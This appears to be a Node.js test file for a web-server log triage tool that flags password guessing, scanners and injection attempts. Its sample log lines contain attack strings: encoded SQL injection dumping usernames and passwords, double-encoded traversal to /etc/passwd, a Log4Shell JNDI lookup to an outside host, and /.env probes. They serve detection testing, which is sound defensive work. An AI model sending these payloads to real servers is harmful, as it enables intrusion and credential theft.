// Tests for the log triage. Run: node --test assets/proofs/test/
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const LogTriage = require("../logs.js");

const UA = '"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"';

function line(ip, sec, request, status, ua) {
  const s = String(sec).padStart(2, "0");
  return ip + " - - [15/Nov/2026:09:20:" + s + " +0000] \"" + request + "\" " + status + " 120 \"-\" " + (ua || UA);
}

function source(result, ip) {
  return result.sources.find((s) => s.ip === ip);
}

test("parses the combined log format", () => {
  const entry = LogTriage.parseLine(line("198.51.100.23", 1, "GET /work/ HTTP/1.1", 200));
  assert.equal(entry.ip, "198.51.100.23");
  assert.equal(entry.method, "GET");
  assert.equal(entry.path, "/work/");
  assert.equal(entry.status, 200);
  assert.match(entry.ua, /Chrome/);
});

test("lines that are not log lines are counted, not guessed at", () => {
  const result = LogTriage.triage("not a log line\n\n" + line("198.51.100.23", 1, "GET / HTTP/1.1", 200));
  assert.equal(result.parsed, 1);
  assert.equal(result.skipped, 1);
});

test("ordinary browsing is not flagged", () => {
  const text = [1, 2, 3].map((s) => line("198.51.100.23", s, "GET / HTTP/1.1", 200)).join("\n");
  const result = LogTriage.triage(text);
  assert.deepEqual(result.sources, []);
  assert.equal(result.clean, 1);
});

test("password guessing followed by a possible sign-in is high", () => {
  const rows = [];
  for (let s = 1; s <= 6; s++) rows.push(line("203.0.113.99", s, "POST /login HTTP/1.1", 401));
  rows.push(line("203.0.113.99", 7, "POST /login HTTP/1.1", 302));
  const src = source(LogTriage.triage(rows.join("\n")), "203.0.113.99");
  assert.equal(src.severity, "high");
  assert.ok(src.labels.some((l) => /may have worked/.test(l)));
});

test("password guessing without success is medium", () => {
  const rows = [];
  for (let s = 1; s <= 5; s++) rows.push(line("203.0.113.98", s, "POST /login HTTP/1.1", 401));
  assert.equal(source(LogTriage.triage(rows.join("\n")), "203.0.113.98").severity, "medium");
});

test("SQL injection is found through URL encoding, and a server error makes it high", () => {
  const quiet = line("192.0.2.44", 1, "GET /products?id=1%27%20OR%20%271%27%3D%271 HTTP/1.1", 404);
  assert.equal(source(LogTriage.triage(quiet), "192.0.2.44").severity, "medium");
  const loud = line("192.0.2.44", 2, "GET /products?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1", 500);
  assert.equal(source(LogTriage.triage(loud), "192.0.2.44").severity, "high");
});

test("path traversal is found, double encoded too", () => {
  const text = line("198.51.100.77", 1, "GET /download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/1.1", 400);
  const src = source(LogTriage.triage(text), "198.51.100.77");
  assert.ok(src.labels.some((l) => /traversal/i.test(l)));
});

test("Log4Shell in a user agent is high", () => {
  const text = line("198.51.100.77", 1, "GET / HTTP/1.1", 200, '"${jndi:ldap://203.0.113.200/a}"');
  assert.equal(source(LogTriage.triage(text), "198.51.100.77").severity, "high");
});

test("a 200 for a secret file is high, a 404 is low", () => {
  assert.equal(source(LogTriage.triage(line("203.0.113.8", 1, "GET /.env HTTP/1.1", 404)), "203.0.113.8").severity, "low");
  assert.equal(source(LogTriage.triage(line("203.0.113.8", 1, "GET /.env HTTP/1.1", 200)), "203.0.113.8").severity, "high");
});

test("known scanners are named", () => {
  const text = line("203.0.113.7", 1, "GET /phpmyadmin/ HTTP/1.1", 404, '"Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)"');
  const src = source(LogTriage.triage(text), "203.0.113.7");
  assert.equal(src.severity, "medium");
  assert.ok(src.labels.some((l) => /Nikto/.test(l)));
});

test("many missing pages from one source is path scanning", () => {
  const rows = [];
  for (let s = 1; s <= 12; s++) rows.push(line("203.0.113.9", s, "GET /old-" + s + " HTTP/1.1", 404));
  const src = source(LogTriage.triage(rows.join("\n")), "203.0.113.9");
  assert.ok(src.labels.some((l) => /scanning/i.test(l)));
});

test("a script client with nothing else is only a note", () => {
  const text = line("192.0.2.10", 1, "GET /api/status HTTP/1.1", 200, '"Go-http-client/2.0"');
  assert.equal(source(LogTriage.triage(text), "192.0.2.10").severity, "info");
});

test("sources are sorted with the most serious first, with evidence lines", () => {
  const text = [
    line("192.0.2.10", 1, "GET /api/status HTTP/1.1", 200, '"Go-http-client/2.0"'),
    line("198.51.100.77", 2, "GET / HTTP/1.1", 200, '"${jndi:ldap://203.0.113.200/a}"'),
  ].join("\n");
  const result = LogTriage.triage(text);
  assert.deepEqual(result.sources.map((s) => s.ip), ["198.51.100.77", "192.0.2.10"]);
  assert.ok(result.sources[0].evidence.length >= 1);
});

// Cases from an outside review of 15 Nov 2026: a status code is a lead, not proof.
test("a 200 for a secret file is a lead to check, not proof it was served", () => {
  const src = source(LogTriage.triage(line("203.0.113.8", 1, "GET /.env HTTP/1.1", 200)), "203.0.113.8");
  const labels = src.labels.join(" ");
  assert.equal(src.severity, "high");
  assert.match(labels, /check what was sent back/);
  assert.doesNotMatch(labels, /was served/);
});

test("a redirect after password guessing may be a sign-in, not proof of one", () => {
  const rows = [];
  for (let s = 1; s <= 6; s++) rows.push(line("203.0.113.99", s, "POST /login HTTP/1.1", 401));
  rows.push(line("203.0.113.99", 7, "POST /login HTTP/1.1", 302));
  const labels = source(LogTriage.triage(rows.join("\n")), "203.0.113.99").labels.join(" ");
  assert.match(labels, /may have worked/);
  assert.doesNotMatch(labels, /successful sign-in/);
});

test("a server error on an injection probe is reported as what it is", () => {
  const text = line("192.0.2.44", 2, "GET /products?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1", 500);
  const labels = source(LogTriage.triage(text), "192.0.2.44").labels.join(" ");
  assert.match(labels, /answered with a server error/);
  assert.doesNotMatch(labels, /made the server fail/);
});
